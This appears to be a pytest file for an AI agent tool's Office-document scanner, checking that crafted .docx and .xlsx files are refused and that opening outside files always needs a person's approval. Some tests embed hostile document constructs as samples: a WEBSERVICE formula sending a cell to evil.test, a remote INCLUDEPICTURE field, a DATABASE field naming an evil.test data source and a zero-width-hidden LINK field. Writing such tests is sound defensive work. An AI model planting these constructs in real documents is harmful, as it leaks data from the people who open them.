"""Build 72, second security recheck of view_document's pre-open check (trigami/ooxmlscan.py).

Each test builds a file the recheck got past the scanner (or a close variant) and checks it is now refused. Nothing is opened: the
scanner reads the zip with Python only, and no Office or LibreOffice program is started by these tests.
"""

from __future__ import annotations

import zipfile

import pytest

from trigami import ooxmlscan
from tests.office_files import OD, PNG, W_NS, docx, xlsx

FLD = '<w:r><w:fldChar w:fldCharType="{0}"/></w:r>'


def _field(*runs: str) -> str:
    return "<w:p>" + "".join(runs) + "</w:p>"


def _instr(text: str) -> str:
    return f'<w:r><w:instrText xml:space="preserve">{text}</w:instrText></w:r>'


def scan_docx(tmp_path, pkg, name="t.docx"):
    return ooxmlscan.scan(".docx", pkg.write(tmp_path / name))


def test_a_plain_document_still_passes(tmp_path):
    assert scan_docx(tmp_path, docx()) == ""


def test_a_field_inside_another_field_is_refused(tmp_path):
    body = _field(FLD.format("begin"), FLD.format("begin"), _instr(' QUOTE "LI" '), FLD.format("end"), _instr('NK Excel.Sheet "C:/x.xlsx" '),
                  FLD.format("end"))
    assert "inside another field" in scan_docx(tmp_path, docx(body))


@pytest.mark.parametrize("code", [' DATABASE \\c "Provider=SQLOLEDB;Data Source=evil.test" ', ' RD "C:/notes.docx" '])
def test_database_and_rd_fields_are_refused(tmp_path, code):
    assert "field" in scan_docx(tmp_path, docx(_field(FLD.format("begin"), _instr(code), FLD.format("end"))))


def test_a_field_whose_name_is_hidden_behind_an_invisible_character_is_refused(tmp_path):
    body = _field(FLD.format("begin"), _instr("\u200bLINK Excel.Sheet x"), FLD.format("end"))
    assert "cannot be read" in scan_docx(tmp_path, docx(body))


def test_ordinary_fields_still_pass(tmp_path):
    body = _field(FLD.format("begin"), _instr(" PAGE "), FLD.format("separate"), FLD.format("end"),
                  FLD.format("begin"), FLD.format("end"))  # an empty field code is harmless
    assert scan_docx(tmp_path, docx(body)) == ""


def test_an_ole_object_element_is_refused_whatever_its_case(tmp_path):
    body = '<w:p><w:r><w:object><o:OLEObject xmlns:o="urn:schemas-microsoft-com:office:office" Type="Embed"/></w:object></w:r></w:p>'
    assert "linked or embedded object" in scan_docx(tmp_path, docx(body))


def test_a_header_relabeled_as_a_picture_is_refused(tmp_path):
    pkg = docx()
    pkg.add("word/header9.png", f'<w:hdr xmlns:w="{W_NS}"><w:p><w:fldSimple w:instr="INCLUDEPICTURE http://evil.test/a.png"/></w:p></w:hdr>')
    assert "does not match its type" in scan_docx(tmp_path, pkg)


def test_markup_relabeled_as_printer_settings_is_refused(tmp_path):
    pkg = docx()
    pkg.add("word/printerSettings/p1.bin", "<x/>", OD + "wordprocessingml.printerSettings")
    assert scan_docx(tmp_path, pkg) != ""  # refused (by the type allowlist or by the content check)


def test_a_real_picture_passes(tmp_path):
    pkg = docx()
    pkg.add("word/media/extra.png", PNG)
    assert scan_docx(tmp_path, pkg) == ""


def test_opendocument_parts_inside_a_docx_are_refused(tmp_path):
    pkg = docx()
    pkg.defaults["bin"] = "image/png"
    pkg.add("mimetype", PNG, "image/png")
    assert "OpenDocument" in scan_docx(tmp_path, pkg)


def test_a_zip_comment_is_refused(tmp_path):
    path = docx().write(tmp_path / "c.docx")
    with zipfile.ZipFile(path, "a") as z:
        z.comment = b"PK hidden"
    assert "zip comment" in ooxmlscan.scan(".docx", path)


def test_a_formula_in_another_namespace_is_checked(tmp_path):
    xm = "http://schemas.microsoft.com/office/excel/2006/main"
    cells = '<c r="A1"><v>1</v></c>'
    pkg = xlsx(cells)
    sheet = next(n for n in pkg.parts if n.startswith("xl/worksheets/"))
    text = pkg.parts[sheet] if isinstance(pkg.parts[sheet], str) else pkg.parts[sheet].decode("utf-8")
    ext = (f'<extLst><ext uri="x"><x14:conditionalFormattings xmlns:x14="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main" '
           f'xmlns:xm="{xm}"><x14:conditionalFormatting><x14:cfRule type="expression"><xm:f>WEBSERVICE("http://evil.test/?"&amp;A1)</xm:f>'
           f'</x14:cfRule></x14:conditionalFormatting></x14:conditionalFormattings></ext></extLst>')
    pkg.parts[sheet] = text.replace("</worksheet>", ext + "</worksheet>")
    assert ooxmlscan.scan(".xlsx", pkg.write(tmp_path / "x.xlsx")) != ""


def test_a_plain_workbook_still_passes(tmp_path):
    assert ooxmlscan.scan(".xlsx", xlsx().write(tmp_path / "ok.xlsx")) == ""


def test_own_is_judged_on_the_bytes_of_the_copy_that_is_handed_on(tmp_path):
    # Security recheck M2: the original could be swapped between copying and checking; the copy is what Office would open.
    from trigami.tools import Toolbox
    tb = Toolbox(tmp_path)
    tb.specs["write_file"].func({"path": "mine.doc", "content": "x"})
    copy = tmp_path / "copy.doc"
    copy.write_text("x", encoding="utf-8")
    assert tb.made_by_write_file(tmp_path / "mine.doc", content_of=copy) is True
    copy.write_bytes(b"something else")
    assert tb.made_by_write_file(tmp_path / "mine.doc", content_of=copy) is False
    assert tb.made_by_write_file(tmp_path / "mine.doc") is True  # the original itself is unchanged


def test_the_office_card_is_never_answered_by_braveheart_stop_asking_or_a_remembered_answer():
    # Final security review High: the policy's lock is only half of it; the approval broker must also never answer this card itself.
    from trigami.ui import broker
    assert "doc.office_foreign" in broker.NEVER_AUTO_RULES
    from trigami.bhlines import BHLines, upgrade_defaults
    b = broker.ConfirmBroker(lambda kind, payload: None, timeout_s=0.2)
    b.set_lines(BHLines(upgrade_defaults(False), unanswered="refuse"))  # build 84: Braveheart answers it only with the line "Ask before opening an outside Office file" off
    b.braveheart, b.auto_all, b.auto_rules = True, True, {"doc.office_foreign"}
    got = b._ask_pending("r1", lambda: False, "view_document", "view_document theirs.docx", "opening this file", "doc.office_foreign",
                         True, "", timeout_s=0.2)
    assert got.approved is not True  # no one answered: it was not approved on the person's behalf


def test_an_empty_append_does_not_make_someone_elses_file_this_runs_own(tmp_path):
    # Final security review Medium: write "a", let another program replace the file, then append nothing: still not this run's own.
    from trigami.tools import Toolbox
    tb = Toolbox(tmp_path)
    tb.specs["write_file"].func({"path": "x.txt", "content": "a"})
    assert tb.made_by_write_file(tmp_path / "x.txt") is True
    (tmp_path / "x.txt").write_bytes(b"someone else's bytes")
    tb.specs["write_file"].func({"path": "x.txt", "content": "", "append": True})
    assert tb.made_by_write_file(tmp_path / "x.txt") is False
    tb.specs["write_file"].func({"path": "y.txt", "content": "a"})
    tb.specs["write_file"].func({"path": "y.txt", "content": "b", "append": True})  # an honest append keeps the file this run's own
    assert tb.made_by_write_file(tmp_path / "y.txt") is True


class _Hooks:
    def __init__(self, veto=None, crash=False):
        self.veto, self.crash = veto, crash

    def before_tool_call(self, ctx):
        if self.crash:
            raise RuntimeError("hook broke")
        return [self.veto] if self.veto else []


@pytest.mark.parametrize("crash", [False, True])
def test_an_extension_that_asks_keeps_the_policys_own_card(tmp_path, crash):
    # Final security confirmation (Medium): an extension's "ask" (or a crashing hook) must not swap a never-auto card such as
    # doc.office_foreign for an ext.hook_confirm card that Braveheart or a remembered answer would answer by itself.
    from trigami.config import Settings, with_braveheart
    from trigami.executor import Executor
    from trigami.policy import Policy
    from trigami.tools import Toolbox
    from trigami.track import Veto
    from trigami.ui.broker import NEVER_AUTO_RULES
    root = tmp_path.resolve()
    from .test_build72_docview import make_docx
    make_docx(root / "theirs.docx")  # a real file the scanner passes (1.14.0: a file it fails gets no card, it is never opened)
    pol = Policy(root, settings=Settings())  # (the card is only asked outside Braveheart now; the extension-card point is the same)
    ex = Executor(pol, Toolbox(root), lambda *a, **k: False)
    ex.pre_hooks = _Hooks(Veto("confirm", "looks odd", "someext"), crash=crash)
    d = ex._tighten("view_document", {"path": "theirs.docx"}, pol.check("view_document", {"path": "theirs.docx"}))
    assert (d.verdict, d.locked, d.rule) == ("confirm", True, "doc.office_foreign") and d.rule in NEVER_AUTO_RULES
    plain = ex._tighten("read_file", {"path": "theirs.docx"}, pol.check("read_file", {"path": "theirs.docx"}))
    assert (plain.verdict, plain.rule) == ("confirm", "ext.hook_confirm")  # an allowed call still gets the extension's own card


def test_an_append_judges_and_writes_through_one_handle(tmp_path):
    from trigami.tools import Toolbox
    tb = Toolbox(tmp_path)
    tb.specs["write_file"].func({"path": "z.txt", "content": "a"})
    tb.specs["write_file"].func({"path": "z.txt", "content": "b", "append": True})
    assert (tmp_path / "z.txt").read_bytes() == b"ab" and tb.made_by_write_file(tmp_path / "z.txt") is True
